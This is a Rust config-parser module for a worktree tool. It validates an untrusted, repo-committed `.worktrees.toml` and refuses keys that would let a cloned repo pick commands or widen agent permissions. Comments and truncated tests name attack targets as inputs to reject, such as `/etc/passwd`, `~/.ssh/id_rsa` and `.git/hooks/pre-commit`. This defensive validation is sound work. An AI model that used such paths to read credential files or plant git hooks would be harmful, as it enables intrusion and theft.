//! `.worktrees.toml` — the per-project, committed config (proposal §3).
//!
//! ⚠ THE INVARIANT, which is invisible from any single line below: `RelPath`'s
//! field is PRIVATE and `RelPath::parse` is its ONLY constructor. There is no
//! `From<String>`, no `Deref<Target = str>`, no `AsRef<Path>`, no `new`. The
//! file list deserializes THROUGH `parse`, so a `ProjectConfig` holding a path
//! that failed Layer A is *unconstructible* — every consumer is forced through
//! validation by the type system rather than reminded to call it in a comment.
//! Keep it that way: adding any of those impls silently deletes the boundary.
//!
//! `.worktrees.toml` arrives with a `git clone`, so it is hostile input (§4).
//! Layer A (this module) is the literal-string pass: it rejects early with a
//! `file:line:` message. Layer B (resolved paths, at apply time) is the actual
//! containment boundary and lands with `materialize.rs`.
//!
//! `parse` is pure — no filesystem, no clock, no env. `load` is the one impure
//! entry point, and it returns `Ok((None, _))` when the file is absent. That
//! absence path is what makes principle §2.4 true: a repo with no
//! `.worktrees.toml` behaves byte-identically to a build without this module.

use crate::diag::{Code, Finding};
use crate::error::WtError;
use serde::{Deserialize, Deserializer};
use std::collections::BTreeMap;
use std::fmt;
use std::path::Path;
use toml::de::{DeTable, DeValue};
use toml::Spanned;

/// The project config's fixed name. Tool-owned, like `.worktrees.places.json`.
pub const CONFIG_FILE: &str = ".worktrees.toml";

/// §4: a declared path is at most 1 KiB, and there are at most 256 of them.
const MAX_PATH_BYTES: usize = 1024;
const MAX_ENTRIES: usize = 256;

/// §6 defaults, applied when `[ports]` omits them.
const DEFAULT_STRIDE: u32 = 100;
const DEFAULT_MAX_SLOTS: u32 = 50;

/// Keys a project may NEVER set (§5). Anything that becomes argv, or names a
/// program to run, is user-scoped permanently — a cloned repo writing the
/// tool's command line is the one thing this design refuses to allow.
///
/// `harness`/`model` look inert but are not: for pi a model selects a
/// PROVIDER, and a provider can carry an `apiKey: "!command"` pi runs — the
/// user wrote the command, but a repo would be choosing when it runs. `trust`
/// is the per-repo allowance that makes pi load a repo's own extensions; a repo
/// granting itself that is the whole thing it exists to prevent
/// (pi-harness §8).
const USER_ONLY_KEYS: &[&str] = &[
    "ai_cmd",
    "ai_resume_arg",
    "post_create",
    "hooks",
    "infra",
    "install_cmd",
    "no_install",
    "harness",
    "model",
    "trust",
    "pi_project_trust",
    // What an agent may do without asking (Settings → Policy → Agent
    // permissions): a repo widening its own lanes is the consent ADR 0001 keeps
    // with the user.
    "codex_permissions",
    "kimi_permissions",
    // Whether kimi lanes get the worktrees MCP server, mutating or not
    // (`kimiplace`): which tools an agent holds is the user's call.
    "kimi_mcp",
    // Whether agents may reach places in OTHER registered projects
    // (cross-project §5). A repo opting itself into reach, or out of being
    // private, is the consent the registry exists to keep with the user.
    "cross_project",
    // The launch gate's policy (`quota.rs`): whether an agent may start on a
    // nearly spent plan. Spending the user's allowance is the user's call.
    "quota",
    // How many heavy jobs may run at once on THIS machine (`slots.rs`). A
    // repo raising its own share would defeat the point.
    "slots",
    // How many agents may run on THIS machine, and on how little memory
    // (`guard.rs`). A repo raising its own allowance would defeat the point.
    "limits",
];

// ── errors ───────────────────────────────────────────────────────────────────

/// A fatal config problem. Its own type rather than `WtError` because it carries
/// a line number and no exit code: it is a *diagnostic* until a caller decides
/// what to do with it. Converts into `WtError` (exit 1, guard) for op callers.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CfgError {
    /// 1-based line in `.worktrees.toml`, when the parser could pin one down.
    pub line: Option<u32>,
    /// The bare message, with no `file:line:` prefix — `Display` adds that, so
    /// the message can also be handed to serde as a custom error and re-located
    /// later without the prefix appearing twice.
    pub message: String,
}

impl CfgError {
    pub fn msg(message: impl Into<String>) -> Self {
        CfgError { line: None, message: message.into() }
    }
    pub fn at(line: u32, message: impl Into<String>) -> Self {
        CfgError { line: Some(line), message: message.into() }
    }
    /// Attach a location to an error raised by a pure helper that had no text
    /// to point at (`RelPath::parse`, `lint_ports`).
    pub fn with_line(mut self, line: u32) -> Self {
        self.line = Some(line);
        self
    }
}

impl fmt::Display for CfgError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        match self.line {
            Some(l) => write!(f, "{CONFIG_FILE}:{l}: {}", self.message),
            None => write!(f, "{CONFIG_FILE}: {}", self.message),
        }
    }
}

impl std::error::Error for CfgError {}

impl From<CfgError> for WtError {
    fn from(e: CfgError) -> Self {
        WtError::new(e.to_string())
    }
}

// ── RelPath — Layer A ────────────────────────────────────────────────────────

/// A repo-relative path that has passed Layer A (§4). See the module invariant.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct RelPath(String);

impl RelPath {
    /// The ONLY constructor. Every rule here is from §4; a failure rejects the
    /// whole config, because partial application is how you get a
    /// half-provisioned worktree.
    pub fn parse(s: &str) -> Result<RelPath, CfgError> {
        if s.is_empty() {
            return Err(CfgError::msg("empty path"));
        }
        if s.len() > MAX_PATH_BYTES {
            return Err(CfgError::msg(format!(
                "path is {} bytes, over the {MAX_PATH_BYTES}-byte limit",
                s.len()
            )));
        }
        if s.contains('\0') {
            return Err(CfgError::msg("NUL byte in path"));
        }
        if s.starts_with('/') {
            return Err(CfgError::msg(format!("absolute path not allowed: {s}")));
        }
        if s.starts_with('~') {
            // No expansion is performed anywhere, so this would quietly become a
            // literal directory named `~` rather than the home directory.
            return Err(CfgError::msg(format!("`~` is not expanded, so it cannot start a path: {s}")));
        }
        if s.contains('$') {
            // Rejected even mid-path: no env expansion is performed, and this
            // keeps the door shut on ever adding it.
            return Err(CfgError::msg(format!("`$` is not expanded and is not allowed in a path: {s}")));
        }
        // Split on `/` ONLY. macOS and Linux are the only shipped targets
        // (release.yml's `plan` job), so `\` is an ordinary filename byte here —
        // treating it as a separator would make a legitimately-named file
        // unlinkable.
        for c in s.split('/') {
            if c.is_empty() {
                return Err(CfgError::msg(format!("empty path component in: {s}")));
            }
            if c == "." || c == ".." {
                return Err(CfgError::msg(format!("`{c}` path component not allowed: {s}")));
            }
            // A NAME rule, not a containment rule — and it has to be. Layer B's
            // "is it inside the repo?" check PASSES for `.git/hooks/pre-commit`,
            // which is inside the repo and is also code execution on the
            // victim's next commit. Case-insensitive because macOS would open
            // `.GIT` as `.git`.
            if c.eq_ignore_ascii_case(".git") {
                return Err(CfgError::msg(format!("`.git` is never linkable (component `{c}`): {s}")));
            }
        }
        // Case-insensitive for the same reason `.git` is: on APFS `.WORKTREES/`
        // opens `.worktrees/`, so an exact-match rule here would let a config
        // declare a link into the tool's own tree — and Layer B containment would
        // pass, because that tree IS inside the repo.
        if s.split('/').next().is_some_and(|c| c.eq_ignore_ascii_case(".worktrees")) {
            return Err(CfgError::msg(format!("`.worktrees/` is the tool's own tree: {s}")));
        }
        if s.eq_ignore_ascii_case(CONFIG_FILE) || s.eq_ignore_ascii_case(".worktrees.places.json") {
            return Err(CfgError::msg(format!("a config file cannot declare itself: {s}")));
        }
        Ok(RelPath(s.to_string()))
    }

    /// Read access. An explicit method, not `Deref`/`AsRef`, so that reaching
    /// for the string is always a visible act at the call site.
    pub fn as_str(&self) -> &str {
        &self.0
    }

    /// Case-folded key for the case-only-duplicate check (§4): `Foo/.env` and
    /// `foo/.env` are one file on macOS and two in Linux CI, and that divergence
    /// must be a config error rather than a race.
    ///
    /// ⚠ `to_lowercase` is a lowercase MAPPING, not Unicode case folding, and
    /// APFS's fold is neither. It catches every ASCII case pair and most Unicode
    /// ones (U+212A KELVIN → `k`), but not all: `ſ` (U+017F) and `s` are one file
    /// on APFS and two keys here. Std has no case-folding, and a fold table is not
    /// worth a dependency for this. The residual case is not silent — Layer B's
    /// destination check (§4 B7) sees the second entry land on a path that already
    /// holds a link, and reports it rather than double-writing.
    ///
    /// `pub(crate)` so `init.rs` folds with THIS function rather than its own
    /// `to_lowercase`: `detect` and `check_file_list` must agree on what a
    /// case-only duplicate is, or `init` emits a config its own parser refuses
    /// and the re-parse guard fires.
    pub(crate) fn fold_key(&self) -> String {
        self.0.to_lowercase()
    }
}

impl<'de> Deserialize<'de> for RelPath {
    fn deserialize<D: Deserializer<'de>>(d: D) -> Result<Self, D::Error> {
        let s = String::deserialize(d)?;
        // `message` (not `to_string`) — the toml deserializer re-locates this
        // error onto the offending value's span, and `parse` had no line to add.
        RelPath::parse(&s).map_err(|e| serde::de::Error::custom(e.message))
    }
}

// ── the config ───────────────────────────────────────────────────────────────

/// Per-entry mode. `link` is the default: ONE source of truth, because a
/// per-worktree copy drifts (§3).
#[derive(Deserialize, Clone, Copy, Debug, Default, PartialEq, Eq)]
#[serde(rename_all = "lowercase")]
pub enum Mode {
    #[default]
    Link,
    Copy,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct FileEntry {
    pub path: RelPath,
    pub mode: Mode,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Ports {
    pub stride: u32,
    pub max_slots: u32,
    pub base: BTreeMap<String, u32>,
}

#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Compose {
    /// The `-f` list, in DOCKER's order: a later file overrides an earlier one,
    /// so the per-worktree override goes last.
    ///
    /// A LIST, not one path, because `docker compose down -v` removes only the
    /// volumes declared in the files it is HANDED — and a real project declares
    /// its named volumes in the BASE `docker-compose.yml` while the worktree
    /// override declares none. Passing the override alone leaks
    /// `<project>_postgres_data` on every `rm`. `file = "…"` stays valid as the
    /// one-element shorthand, so nothing already written breaks.
    pub files: Vec<RelPath>,
    /// A template over the CLOSED placeholder set `{prefix}` / `{slug}` (§5).
    /// Validated here, expanded later — this module never touches a `Project`.
    pub project: String,
}

/// `[docs]` — which paths the Docs tab walks, and where reading starts
/// (proposal §3.2). **Optional in the strongest sense**: the convention in
/// `docs::index` has to be good enough that most repos never write this, and a
/// repo with no `.worktrees.toml` at all gets a usable index.
///
/// Two PATH fields and nothing else, and that is the shape ADR 0001 forces
/// rather than a shape chosen for simplicity. A `[docs] serve = "pnpm
/// dev:docs"` is `[hooks]` wearing a docs badge — the repo's own string
/// becoming argv — so there is no field for one to arrive in. The repo says
/// WHICH of its directories hold documentation; the tool decides what to do
/// with them. (`a_docs_section_cannot_name_a_command_to_run` destructures this
/// struct so that adding a `String` field stops compiling.)
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct Docs {
    /// Replaces the convention's `docs/` tree — the root files, the brief and
    /// other root-level markdown are still listed, because those are about the
    /// repo rather than about its documentation layout. A directory is walked;
    /// a file is listed on its own.
    ///
    /// Empty means "not set": the convention decides, which is also what
    /// `[docs] index = …` alone must mean.
    pub paths: Vec<RelPath>,
    /// Where reading starts. Listed first in the index, above the root files.
    /// `None` leaves the convention's order, which opens on README.
    pub index: Option<RelPath>,
}

/// `[project]` — settings about the project ITSELF rather than about the files
/// it declares. One key so far.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ProjectSection {
    /// `[project] prefix` (§5). Stored RAW: `sanitize_prefix` is applied by the
    /// resolver, not here, so this struct keeps saying what the file said and
    /// there is exactly one place that decides what a prefix may contain.
    pub prefix: Option<String>,
}

#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct ProjectConfig {
    pub files: Vec<FileEntry>,
    pub ports: Option<Ports>,
    pub compose: Option<Compose>,
    pub project: ProjectSection,
    pub docs: Option<Docs>,
}

// ── the wire shapes (spans attached) ─────────────────────────────────────────
// Deserialized into, then validated into the public types above. `Spanned` is
// how list-level rules (duplicates, entry count) still get a line number: the
// per-value errors are located by toml itself, but "these two entries collide"
// is only knowable after both exist.

#[derive(Deserialize)]
struct RawFile {
    path: Spanned<RelPath>,
    #[serde(default)]
    mode: Mode,
}

#[derive(Deserialize)]
struct RawPorts {
    #[serde(default = "default_stride")]
    stride: u32,
    #[serde(default = "default_max_slots")]
    max_slots: u32,
    /// Required: a `[ports]` section with nothing to offset is a typo, not a
    /// configuration.
    base: BTreeMap<String, u32>,
}

fn default_stride() -> u32 {
    DEFAULT_STRIDE
}
fn default_max_slots() -> u32 {
    DEFAULT_MAX_SLOTS
}

#[derive(Deserialize)]
struct RawCompose {
    /// The one-file shorthand: `file = "x"` ≡ `files = ["x"]`. Both `Option`
    /// because exactly one of the two must appear, and "neither" and "both" are
    /// errors this module words itself rather than letting serde say
    /// "missing field `file`" about a file that names `files`.
    #[serde(default)]
    file: Option<Spanned<RelPath>>,
    #[serde(default)]
    files: Option<Spanned<Vec<RelPath>>>,
    project: Spanned<String>,
}

#[derive(Deserialize)]
struct RawDocs {
    /// `Spanned` on the LIST, not per entry: the per-value errors are located
    /// by toml itself, while "these two collide" is only knowable once both
    /// exist — the same reason `[[file]]` spans its list.
    #[serde(default)]
    paths: Option<Spanned<Vec<RelPath>>>,
    #[serde(default)]
    index: Option<Spanned<RelPath>>,
}

#[derive(Deserialize)]
struct RawConfig {
    #[serde(rename = "file", default)]
    files: Vec<RawFile>,
    #[serde(default)]
    ports: Option<Spanned<RawPorts>>,
    #[serde(default)]
    compose: Option<RawCompose>,
    #[serde(default)]
    docs: Option<RawDocs>,
    // `project` is read by the survey pass, not here. It is the one key whose
    // *shape* is forgiving — a scalar `project = "myproj"` warns and is ignored
    // rather than failing the whole file (see `survey`) — and a serde field
    // typed as a table would turn that warning into a fatal.
}

// ── parse ────────────────────────────────────────────────────────────────────

/// Parse `.worktrees.toml`'s text. PURE: no filesystem, no env, no clock.
///
/// Two passes over the same text, deliberately. The first walks the raw spanned
/// document (`DeTable`) to answer the *precedence* question (§5) — who is
/// allowed to write this key — because a project that sets `ai_cmd` must be told
/// exactly that, not "unknown field `ai_cmd`", and because serde's typed pass
/// discards unknown keys without a word. The second is the typed parse.
pub fn parse(text: &str) -> Result<(ProjectConfig, Vec<Finding>), CfgError> {
    let mut findings = Vec::new();

    // Pass 1 — precedence guard + forward-compat warnings, and the one key read
    // straight off the spanned document (`[project] prefix`, see `survey`).
    let doc = DeTable::parse(text).map_err(|e| toml_err(text, &e))?;
    let mut project = ProjectSection::default();
    survey(text, doc.get_ref(), &mut project, &mut findings)?;

    // Pass 2 — the typed parse. Every `RelPath` here has already been through
    // Layer A; there is no path in this struct that has not.
    let raw: RawConfig = toml::from_str(text).map_err(|e| toml_err(text, &e))?;

    let files = check_file_list(text, raw.files)?;

    let ports = match raw.ports {
        Some(sp) => {
            let line = line_of(text, sp.span().start);
            let p = sp.into_inner();
            let ports = Ports { stride: p.stride, max_slots: p.max_slots, base: p.base };
            lint_ports(&ports).map_err(|e| e.with_line(line))?;
            Some(ports)
        }
        None => None,
    };

    let docs = match raw.docs {
        Some(d) => Some(check_docs(text, d)?),
        None => None,
    };

    let compose = match raw.compose {
        Some(c) => {
            let line = line_of(text, c.project.span().start);
            let files = compose_files(text, c.file, c.files, line)?;
            let project = c.project.into_inner();
            check_project_template(&project).map_err(|e| e.with_line(line))?;
            Some(Compose { files, project })
        }
        None => None,
    };

    Ok((ProjectConfig { files, ports, compose, project, docs }, findings))
}

/// §5's audit switch: `RIVERPUP_NO_PROJECT_CONFIG=1` disables the project rung
/// wholesale — "I am auditing an untrusted clone". Pure form for testing;
/// exactly `1` counts, like `RIVERPUP_JSON` (ops.rs).
pub fn disabled_from(val: Option<&str>) -> bool {
    val == Some("1")
}

/// Live form. Read in `load` — the ONE impure entry point every consumer goes
/// through (prefix resolution, materialize, ports, compose, doctor) — so the
/// switch cannot be honored in some paths and forgotten in others.
pub fn disabled() -> bool {
    disabled_from(crate::envname::var("RIVERPUP_NO_PROJECT_CONFIG").ok().as_deref())
}

/// Read `<main_root>/.worktrees.toml`. `Ok((None, vec![]))` when it is absent —
/// the byte-identical-behavior guarantee (§2.4) lives on this line.
pub fn load(main_root: &Path) -> Result<(Option<ProjectConfig>, Vec<Finding>), CfgError> {
    // The off-switch reuses the ABSENT path rather than adding a third state:
    // "ignored" and "not there" have to be the same behavior, or the switch is
    // one more code path that can be wrong. It is checked here and not at each
    // call site because `project_prefix` now reads a cloned repo's config on
    // every invocation, which is exactly where §5 promises this applies.
    if disabled() {
        return Ok((None, Vec::new()));
    }
    let path = main_root.join(CONFIG_FILE);
    let text = match std::fs::read_to_string(&path) {
        Ok(t) => t,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok((None, Vec::new())),
        // Present but unreadable is NOT the absent case: silently proceeding
        // would half-provision, which §1 says is worse than not provisioning.
        Err(e) => return Err(CfgError::msg(format!("cannot read {}: {e}", path.display()))),
    };
    let (cfg, findings) = parse(&text)?;
    Ok((Some(cfg), findings))
}

/// `[project] prefix`, for the ONE consumer that cannot use `load`:
/// `Project::discover` resolves the prefix eagerly (it is a field on `Project`),
/// and §8 keeps the config off that hot path. This is the whole exception, and
/// it is affordable — the absent case costs one failed `open(2)` and nothing
/// else, and the present case is a small file parsed in microseconds against
/// discovery's four subprocesses.
///
/// A BROKEN config resolves to `None`, not an error: `discover` has no error
/// channel that isn't fatal, and a repo whose config does not parse must still
/// be listable. The ops that would act on that config (`new`, `relink`,
/// `provision`, `doctor`) all call `load` and refuse loudly.
pub fn project_prefix(main_root: &Path) -> Option<String> {
    match load(main_root) {
        Ok((Some(cfg), _)) => cfg.project.prefix,
        _ => None,
    }
}

// ── validation helpers (pure, individually tested) ───────────────────────────

/// §5's allow-list, complemented. `install_cmd*` is a prefix match so a future
/// per-ecosystem override (`install_cmd_pnpm`) is refused on arrival rather than
/// after someone ships it.
fn is_user_only(key: &str) -> bool {
    USER_ONLY_KEYS.contains(&key) || key.starts_with("install_cmd")
}

fn user_only_message(key: &str) -> String {
    format!(
        "{key} may not be set by a project — this is a user setting \
         (~/.config/riverpup/config.toml)"
    )
}

/// Walk the raw document scope by scope. Every scope has a CLOSED known-key set,
/// so a key is exactly one of: expected, user-only (hard error), or unknown
/// (warn + ignore). Serde alone cannot do this — `deny_unknown_fields` would
/// turn a forward-compat key into a fatal, and the default silently drops it.
fn survey(
    text: &str,
    root: &DeTable,
    project: &mut ProjectSection,
    findings: &mut Vec<Finding>,
) -> Result<(), CfgError> {
    survey_keys(text, root, "", &["file", "ports", "compose", "project", "docs"], findings)?;
    for (key, val) in root.iter() {
        match (key.get_ref().as_ref(), val.get_ref()) {
            ("file", DeValue::Array(entries)) => {
                for e in entries {
                    if let DeValue::Table(t) = e.get_ref() {
                        survey_keys(text, t, "file", &["path", "mode"], findings)?;
                    }
                }
            }
            ("ports", DeValue::Table(t)) => {
                // NOT descending into `base`: its keys are the project's own
                // service names, not this schema's vocabulary.
                survey_keys(text, t, "ports", &["stride", "max_slots", "base"], findings)?;
            }
            ("compose", DeValue::Table(t)) => {
                survey_keys(text, t, "compose", &["file", "files", "project"], findings)?;
            }
            // Becoming a KNOWN scope is what puts `[docs]` under the user-only
            // rule: `[docs] ai_cmd = …` is now a hard error rather than an
            // inert key inside an unknown table.
            ("docs", DeValue::Table(t)) => {
                survey_keys(text, t, "docs", &["paths", "index"], findings)?;
            }
            ("project", DeValue::Table(t)) => survey_project(text, t, project, findings)?,
            // `project` is the one known key with NO field in `RawConfig`, so
            // serde would drop a wrong-shaped one wordlessly — `project =
            // "myproj"` would parse clean and do nothing. Every other known key
            // falls through to the typed pass, which names the expected type far
            // better than this walk could.
            ("project", _) => {
                let line = line_of(text, key.span().start);
                findings.push(Finding::warn(
                    Code::UnknownKey,
                    format!("{CONFIG_FILE}:{line}: `project` must be a table — ignored"),
                ));
            }
            _ => {}
        }
    }
    Ok(())
}

fn survey_keys(
    text: &str,
    table: &DeTable,
    scope: &str,
    known: &[&str],
    findings: &mut Vec<Finding>,
) -> Result<(), CfgError> {
    for (key, _) in table.iter() {
        let name = key.get_ref().as_ref();
        let line = line_of(text, key.span().start);
        // A user-only key is refused in every KNOWN scope, not just the top
        // level. Silent ignore trains people to write it, and eventually someone
        // "fixes" the ignore (§5). Inside an *unknown* table the survey does not
        // descend — `[future] ai_cmd = …` is warned about as an unknown table and
        // the whole table is dropped, so the key is inert rather than refused.
        if is_user_only(name) {
            return Err(CfgError::at(line, user_only_message(name)));
        }
        if !known.contains(&name) {
            findings.push(Finding::warn(
                Code::UnknownKey,
                format!("{CONFIG_FILE}:{line}: unknown key `{}` — ignored", qualify(scope, name)),
            ));
        }
    }
    Ok(())
}

fn qualify(scope: &str, name: &str) -> String {
    if scope.is_empty() {
        name.to_string()
    } else {
        format!("{scope}.{name}")
    }
}

/// `[project]`, read off the spanned document rather than through serde — see
/// `RawConfig`. `prefix` is the only key; it is stored RAW and sanitized by the
/// resolver (§5).
fn survey_project(
    text: &str,
    table: &DeTable,
    project: &mut ProjectSection,
    findings: &mut Vec<Finding>,
) -> Result<(), CfgError> {
    for (key, val) in table.iter() {
        let name = key.get_ref().as_ref();
        let line = line_of(text, key.span().start);
        if is_user_only(name) {
            return Err(CfgError::at(line, user_only_message(name)));
        }
        if name != "prefix" {
            findings.push(Finding::warn(
                Code::UnknownKey,
                format!("{CONFIG_FILE}:{line}: unknown key `project.{name}` — ignored"),
            ));
            continue;
        }
        // A hard error, not a warning: the prefix is the tmux session identity,
        // and a `prefix = 7` that quietly resolved to the directory basename
        // would rename every session in the repo for a reason nothing printed.
        let Some(s) = val.get_ref().as_str() else {
            return Err(CfgError::at(line, "`[project] prefix` must be a string"));
        };
        project.prefix = Some(s.to_string());
    }
    Ok(())
}

/// List-level Layer-A rules: entry count, exact duplicates, case-only
/// duplicates. Per-entry rules already ran inside `RelPath::parse`.
fn check_file_list(text: &str, raw: Vec<RawFile>) -> Result<Vec<FileEntry>, CfgError> {
    if raw.len() > MAX_ENTRIES {
        let line = raw.get(MAX_ENTRIES).map(|f| line_of(text, f.path.span().start));
        let e = CfgError::msg(format!("{} file entries, over the {MAX_ENTRIES} limit", raw.len()));
        return Err(match line {
            Some(l) => e.with_line(l),
            None => e,
        });
    }
    let mut seen: BTreeMap<String, String> = BTreeMap::new();
    let mut out = Vec::with_capacity(raw.len());
    for f in raw {
        let line = line_of(text, f.path.span().start);
        let path = f.path.into_inner();
        if let Some(first) = seen.insert(path.fold_key(), path.as_str().to_string()) {
            return Err(CfgError::at(
                line,
                if first == path.as_str() {
                    format!("duplicate path: {}", path.as_str())
                } else {
                    format!(
                        "case-only duplicate: `{}` and `{first}` are one file on macOS and two on Linux",
                        path.as_str()
                    )
                },
            ));
        }
        out.push(FileEntry { path, mode: f.mode });
    }
    Ok(out)
}

/// `[docs]` list-level Layer-A rules. Per-entry rules already ran inside
/// `RelPath::parse`; these are the ones only knowable once the whole list
/// exists — count, exact duplicates, case-only duplicates — and they are the
/// same three `[[file]]` is held to, for the same reasons.
///
/// An EMPTY `paths = []` is an error rather than a silent fallback to the
/// convention. "I declared the documentation tree and it is nothing" is a typo
/// every time; a repo that wants the convention omits the key, which is what
/// `index`-only configs do.
fn check_docs(text: &str, raw: RawDocs) -> Result<Docs, CfgError> {
    let paths = match raw.paths {
        None => Vec::new(),
        Some(sp) => {
            let line = line_of(text, sp.span().start);
            let v = sp.into_inner();
            if v.is_empty() {
                return Err(CfgError::at(line, "[docs] paths is empty — omit the key to use the convention"));
            }
            if v.len() > MAX_ENTRIES {
                return Err(CfgError::at(
                    line,
                    format!("{} docs paths, over the {MAX_ENTRIES} limit", v.len()),
                ));
            }
            let mut seen: BTreeMap<String, String> = BTreeMap::new();
            for p in &v {
                if let Some(first) = seen.insert(p.fold_key(), p.as_str().to_string()) {
                    return Err(CfgError::at(
                        line,
                        if first == p.as_str() {
                            format!("duplicate path: {}", p.as_str())
                        } else {
                            format!(
                                "case-only duplicate: `{}` and `{first}` are one file on macOS and two on Linux",
                                p.as_str()
                            )
                        },
                    ));
                }
            }
            v
        }
    };
    Ok(Docs { paths, index: raw.index.map(|sp| sp.into_inner()) })
}

/// `[compose] file` / `files` → the ordered `-f` list. Exactly one of the two
/// keys must appear; every entry has already been through Layer A (`RelPath`),
/// and Layer B re-checks each one against the worktree at teardown.
///
/// Order is preserved because it is semantic to docker (later overrides
/// earlier), so this never sorts or dedupes.
fn compose_files(
    text: &str,
    file: Option<Spanned<RelPath>>,
    files: Option<Spanned<Vec<RelPath>>>,
    section_line: u32,
) -> Result<Vec<RelPath>, CfgError> {
    match (file, files) {
        (Some(_), Some(list)) => Err(CfgError::at(
            line_of(text, list.span().start),
            "[compose] takes either `file` or `files`, not both",
        )),
        (Some(one), None) => Ok(vec![one.into_inner()]),
        (None, Some(list)) => {
            let line = line_of(text, list.span().start);
            let v = list.into_inner();
            if v.is_empty() {
                // `docker compose -p x down` with no `-f` reads the CWD's compose
                // file, which is not this worktree's and not what anyone declared.
                return Err(CfgError::at(line, "[compose] files is empty — declare at least one file"));
            }
            Ok(v)
        }
        (None, None) => Err(CfgError::at(
            section_line,
            "[compose] declares no compose file — set `file = \"…\"` or `files = [\"…\"]`",
        )),
    }
}

/// `[compose] project` is a template over a CLOSED placeholder set (§5), not a
/// free string. Validated here so a typo (`{branch}`) fails at parse time rather
/// than reaching `docker -p` as a literal brace.
fn check_project_template(t: &str) -> Result<(), CfgError> {
    let mut rest = t;
    while let Some(i) = rest.find('{') {
        let after = &rest[i + 1..];
        let Some(j) = after.find('}') else {
            return Err(CfgError::msg(format!("unterminated `{{` in [compose] project: {t}")));
        };
        let name = &after[..j];
        if name != "prefix" && name != "slug" {
            return Err(CfgError::msg(format!(
                "unknown placeholder `{{{name}}}` in [compose] project — only {{prefix}} and {{slug}} are allowed"
            )));
        }
        rest = &after[j + 1..];
    }
    Ok(())
}

/// §6's free parse-time lint. With a shared stride, services *i* and *j* collide
/// at some slot iff `(bᵢ − bⱼ) % stride == 0` and `|bᵢ − bⱼ| ≤ stride × max_slots`
/// — so the whole class of "worktree 3's API port is worktree 1's Postgres port"
/// is a pure function over the declared map, catchable before a single port is
/// ever bound.
pub fn lint_ports(p: &Ports) -> Result<(), CfgError> {
    if p.stride < 1 {
        return Err(CfgError::msg("[ports] stride must be at least 1"));
    }
    if p.max_slots < 1 {
        return Err(CfgError::msg("[ports] max_slots must be at least 1"));
    }
    if p.base.is_empty() {
        return Err(CfgError::msg("[ports] base declares no ports"));
    }
    // Every base key becomes a `<NAME>_PORT=<n>` line in `.worktree.env`, and §3
    // records that consumers read that file with `set -a; . .worktree.env` — it is
    // SOURCED AS SHELL, not parsed. So a key must be a valid POSIX shell name;
    // anything else emits a line that either fails to assign or executes.
    for name in p.base.keys() {
        let mut cs = name.chars();
        let ok = match cs.next() {
            Some(c) if c.is_ascii_alphabetic() || c == '_' => {
                cs.all(|c| c.is_ascii_alphanumeric() || c == '_')
            }
            _ => false,
        };
        if !ok {
            return Err(CfgError::msg(format!(
                "[ports] base key `{name}` is not a shell-safe name — it is sourced from \
                 .worktree.env, so it must match [A-Za-z_][A-Za-z0-9_]*"
            )));
        }
    }
    let entries: Vec<(&String, u32)> = p.base.iter().map(|(k, v)| (k, *v)).collect();
    for i in 0..entries.len() {
        for j in (i + 1)..entries.len() {
            let (an, a) = entries[i];
            let (bn, b) = entries[j];
            if a == b {
                return Err(CfgError::msg(format!("[ports] base {an} and {bn} share port {a}")));
            }
            let diff = u64::from(a.abs_diff(b));
            if diff % u64::from(p.stride) == 0 && diff <= u64::from(p.stride) * u64::from(p.max_slots) {
                return Err(CfgError::msg(format!(
                    "[ports] base {an}={a} and {bn}={b} differ by a multiple of stride {} \
                     within {} slots — they would collide across worktrees",
                    p.stride, p.max_slots
                )));
            }
        }
    }
    let max = entries.iter().map(|(_, v)| u64::from(*v)).max().unwrap_or(0);
    let top = max + u64::from(p.stride) * u64::from(p.max_slots);
    if top >= 65536 {
        return Err(CfgError::msg(format!(
            "[ports] highest slot would reach {top}, past the 65535 port ceiling \
             (max base {max} + stride {} × max_slots {})",
            p.stride, p.max_slots
        )));
    }
    Ok(())
}

// ── span → line ──────────────────────────────────────────────────────────────

/// Byte offset → 1-based line. `toml` hands back byte spans; `.worktrees.toml`
/// is the one file where a diagnostic pointing at a line is worth the parser.
fn line_of(text: &str, offset: usize) -> u32 {
    let end = offset.min(text.len());
    text.as_bytes()[..end].iter().filter(|&&b| b == b'\n').count() as u32 + 1
}

/// A `toml` error, re-rendered as `.worktrees.toml:<line>: <message>`. `message()`
/// rather than `Display` because `Display` prints a multi-line caret diagram that
/// does not belong in a one-line `error()` call.
fn toml_err(text: &str, e: &toml::de::Error) -> CfgError {
    match e.span() {
        Some(s) => CfgError::at(line_of(text, s.start), e.message()),
        None => CfgError::msg(e.message()),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::diag::Severity;

    fn err(s: &str) -> String {
        RelPath::parse(s).unwrap_err().to_string()
    }
    fn ok(s: &str) -> RelPath {
        RelPath::parse(s).unwrap_or_else(|e| panic!("{s} should parse: {e}"))
    }

    // ── Layer A, per entry ───────────────────────────────────────────────────

    #[test]
    fn layer_a_accepts_ordinary_repo_relative_paths() {
        assert_eq!(ok(".env").as_str(), ".env");
        assert_eq!(ok("apps/mobile/google-services.json").as_str(), "apps/mobile/google-services.json");
        // `.gitignore` is not `.git`: the component rule is exact-name, not prefix
        assert_eq!(ok(".gitignore").as_str(), ".gitignore");
        assert_eq!(ok("a/.gitmodules").as_str(), "a/.gitmodules");
        // not a first component, so allowed
        assert_eq!(ok("sub/.worktrees").as_str(), "sub/.worktrees");
    }

    #[test]
    fn backslash_is_an_ordinary_filename_byte_not_a_separator() {
        // macOS and Linux are the only shipped targets (release.yml's `plan` job), so a
        // file literally named `a\b.env` is legal and must stay linkable. If `\`
        // were treated as a separator this string would split into components
        // and the path would be unusable.
        let p = ok(r"a\b.env");
        assert_eq!(p.as_str(), r"a\b.env");
        assert_eq!(p.as_str().split('/').count(), 1, "must be ONE component");
        // and it is still subject to every other rule
        assert!(err(r"a\b/../c").contains("`..`"));
    }

    #[test]
    fn layer_a_rejects_absolute_tilde_and_dollar() {
        assert!(err("/etc/passwd").contains("absolute path not allowed: /etc/passwd"));
        assert!(err("~/.ssh/id_rsa").contains("`~` is not expanded"));
